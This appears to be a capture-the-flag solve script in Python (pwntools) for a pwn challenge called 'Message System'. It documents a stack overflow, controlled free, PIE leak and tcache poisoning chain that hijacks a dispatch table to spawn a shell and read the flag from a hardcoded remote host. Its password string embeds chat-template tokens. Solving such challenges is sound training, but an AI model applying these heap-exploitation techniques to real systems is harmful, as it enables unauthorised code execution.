#!/usr/bin/env python3
# Exploit for CSCV-2026 PWN "Message System"
#
# Vulnerabilities
# ----------------
#  * Configure size accepts a negative value. validate_size() returns abs(n)
#    for |n|<=0x78, but the caller stores the ORIGINAL (negative) n into the
#    global at 0x5b48, which Create-message uses as the read length.  A negative
#    length makes the byte-at-a-time reader sub_18c3() loop until '\n'/EOF, i.e.
#    an unbounded stack write into the message object `obj = main_rbp-0xe0`.
#    The object is 0xd0 bytes and the stack canary sits at obj+0xd8, so we can
#    freely overwrite obj+0xc8 (the message-pointer field) with any 8 bytes.
#  * "Send message" calls free(obj+0xc8) after strlen/write, and "View" prints
#    *(obj+0xc8) as %s => controlled free / arbitrary read.
#  * "Call support" prints the uninitialised qword [rbp-0x1030].  Configure
#    priority stores &global_0x5b4c into that slot.  Crucially, an INVALID
#    priority value still primes the slot but does NOT write the priority
#    global, so 0x5b4c stays 0 => leak PIE while keeping the 8-byte word at
#    0x5b48 == {size,priority} == 0x70 (a valid tcache size). [KEY INSIGHT]
#  * No RELRO: GOT writable, hidden win() at PIE+0x21be = system("/bin/sh").
#
# Exploit chain
# -------------
#  1. Prime the leak slot with an invalid priority; Call support leaks PIE.
#  2. size=-1 (unbounded) + Create arms obj+0xc8 = PIE+0x5b50.  Set size=0x70
#     so the fake chunk header at 0x5b48 == 0x70, then Send frees the .bss fake
#     chunk into tcache bin 0x70.
#  3. Each subsequent Create's malloc(0x64) returns the .bss fake chunk and its
#     memcpy(buf, obj, 0x64) gives a controlled 0x64-byte write into .bss.  We
#     walk the fake chunk forward by 0x60 (0x5b50 -> 0x5bb0 -> ... -> 0x5d30),
#     planting a valid 0x70 size field for the next fake chunk each step.
#  4. The final write sets the authenticated dispatch-table pointer at 0x5d50 to
#     a fake table at 0x5b50, whose entry #1 (0x5b58) we already filled with
#     win().  Auth flag kept 1, exit flag kept 0.
#  5. Calling menu option 1 jumps to win() -> /bin/sh -> cat /flag.txt.
#
# Usage:
#   python3 solve.py                 # remote 113.20.103.216:1337
#   python3 solve.py --local ./challenge
#   python3 solve.py <host> <port>

import sys, re, time, argparse
from pwn import *

context.binary = elf = ELF('./challenge', checksec=False)
context.log_level = 'info'

HOST, PORT = '113.20.103.216', 1337

WIN         = 0x21be
TABLE_PTR   = 0x5d50          # global function-pointer-table pointer
SIZE_GLOBAL = 0x5b48          # int message size; also low dword of fake size
PRIO_GLOBAL = 0x5b4c          # int priority; high dword of fake size (must be 0)

PASSWORD = b'<|eot_id|><|im_end|>pwd=guest'

# fake-chunk walk: each chunk is 0x70, stride 0x60 so chunk_i-8 is chunk_{i-1}+0x58
WALK = [0x5b50, 0x5bb0, 0x5c10, 0x5c70, 0x5cd0, 0x5d30]


class Exploit:
    def __init__(self, io):
        self.io = io

    # -- plumbing ----------------------------------------------------------
    def menu(self):
        self.io.recvuntil(b'> ')

    def login(self):
        self.menu()
        self.io.sendline(b'1')
        self.io.recvuntil(b'Password: ')
        self.io.sendline(PASSWORD)
        self.menu()

    def set_size(self, n):
        self.io.sendline(b'1')
        self.io.recvuntil(b'Max message size: ')
        self.io.sendline(str(n).encode())
        self.menu()

    def prime_leak_no_set(self):
        """Configure priority with an out-of-range value: primes
        [rbp-0x1030] with &0x5b4c but leaves priority == 0."""
        self.io.sendline(b'2')
        self.io.recvuntil(b'New priority (1-10): ')
        self.io.sendline(b'0')
        self.menu()

    def leak_pie(self):
        self.io.sendline(b'6')
        self.io.recvuntil(b'): ')
        self.io.sendline(b'AAAA')          # must not start with "ID-"
        data = self.io.recvuntil(b'> ')
        m = re.search(rb'ID: (\d+)', data)
        if not m:
            raise RuntimeError('leak failed: %r' % data[-200:])
        pie = int(m.group(1)) - PRIO_GLOBAL
        if pie & 0xfff:
            raise RuntimeError('bad PIE base %#x' % pie)
        return pie

    def create(self, obj_ptr=None, table_word=None, extra=None, terminate=True):
        """Create a message.  The unbounded reader lets us fill obj[0..0xcf].
        obj[0..0x63] are copied verbatim to the malloc'd buffer (our .bss write
        target once malloc is poisoned)."""
        buf = bytearray(0xd0)
        buf[0x58:0x60] = p64(0x70)          # next fake chunk's size field
        if table_word is not None:
            buf[0x08:0x10] = p64(table_word)  # fake dispatch table entry #1
        for off, val in (extra or {}).items():
            buf[off:off + 8] = p64(val)
        if obj_ptr is None:
            buf[0xc8:0xd0] = p64(0)         # leave no message -> no Send
        else:
            buf[0xc8:0xd0] = p64(obj_ptr)
        self.io.sendline(b'3')
        self.io.recvuntil(b'Enter message: ')
        self.io.send(payload_bytes(buf, terminate))
        self.menu()

    def send(self):
        self.io.sendline(b'5')
        self.menu()

    # -- exploit -----------------------------------------------------------
    def run(self, local=False):
        self.login()

        # 1. PIE leak (keep priority == 0)
        self.prime_leak_no_set()
        pie = self.leak_pie()
        log.success('PIE base = %#x', pie)
        win = pie + WIN

        # 2. arm obj+0xc8 = fake .bss chunk, make 8-byte size field 0x70, free it
        self.set_size(-1)
        self.create(obj_ptr=pie + 0x5b50)
        self.set_size(0x70)                  # *(int*)0x5b48 = 0x70, priority = 0
        self.send()                          # free(pie+0x5b50) -> tcache[0x70]
        self.set_size(-1)                    # unbounded reads from now on

        # 3. walk .bss planting fake 0x70 chunks; fill fake-table entry #1 = win
        for i, cur in enumerate(WALK):
            nxt = WALK[i + 1] if i + 1 < len(WALK) else None
            if nxt is None:
                # final write: hijack the dispatch-table pointer at 0x5d50
                self.create(
                    obj_ptr=None,
                    extra={0x20: pie + 0x5b50,   # *(0x5d50) = &fake_table
                           0x28: 1,              # auth stays 1
                           0x2c: 0},             # exit stays 0
                )
                break
            self.create(
                obj_ptr=pie + nxt,
                table_word=(win if i == 0 else None),
            )
            self.send()

        # 4. dispatch now reads table = 0x5b50, table[1] = win()
        log.info('hijacked dispatch table -> win()')
        self.io.sendline(b'1')
        time.sleep(0.5)
        self.io.sendline(b'echo __OK__; id; echo FLAG:; cat /flag.txt 2>/dev/null; cat flag.txt 2>/dev/null; echo __END__')
        out = b''
        try:
            out = self.io.recvuntil(b'__END__', timeout=8)
        except Exception:
            out = self.io.recvrepeat(timeout=3)
        txt = out.decode(errors='replace')
        print(txt)
        m = re.search(r'(CSCV2026\{[^}]+\})', txt)
        if m:
            print('[+] FLAG: %s' % m.group(1))
            return m.group(1)
        print('[-] no flag parsed (shell may still have worked)')
        return None


def payload_bytes(buf, terminate):
    p = bytes(buf)
    if terminate:
        p += b'\n'
    return p


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('host', nargs='?', default=HOST)
    ap.add_argument('port', nargs='?', type=int, default=PORT)
    ap.add_argument('--local', metavar='BIN', help='run locally against BIN')
    ap.add_argument('--retries', type=int, default=8, help='remote connection attempts')
    ap.add_argument('--keep', action='store_true', help='drop into an interactive shell')
    args = ap.parse_args()

    for attempt in range(max(1, args.retries)):
        io = None
        try:
            if args.local:
                io = process([args.local], stdin=PIPE, stdout=PIPE, stderr=STDOUT)
            else:
                io = remote(args.host, args.port, timeout=8)
            ex = Exploit(io)
            flag = ex.run(local=bool(args.local))
            if flag:
                if args.keep:
                    io.interactive()
                return 0
            log.warning('attempt %d: no flag, retrying', attempt)
        except Exception as e:
            log.warning('attempt %d failed: %s', attempt, e)
        finally:
            if io is not None:
                try:
                    io.close()
                except Exception:
                    pass
        time.sleep(1.0)
    return 1


if __name__ == '__main__':
    main()
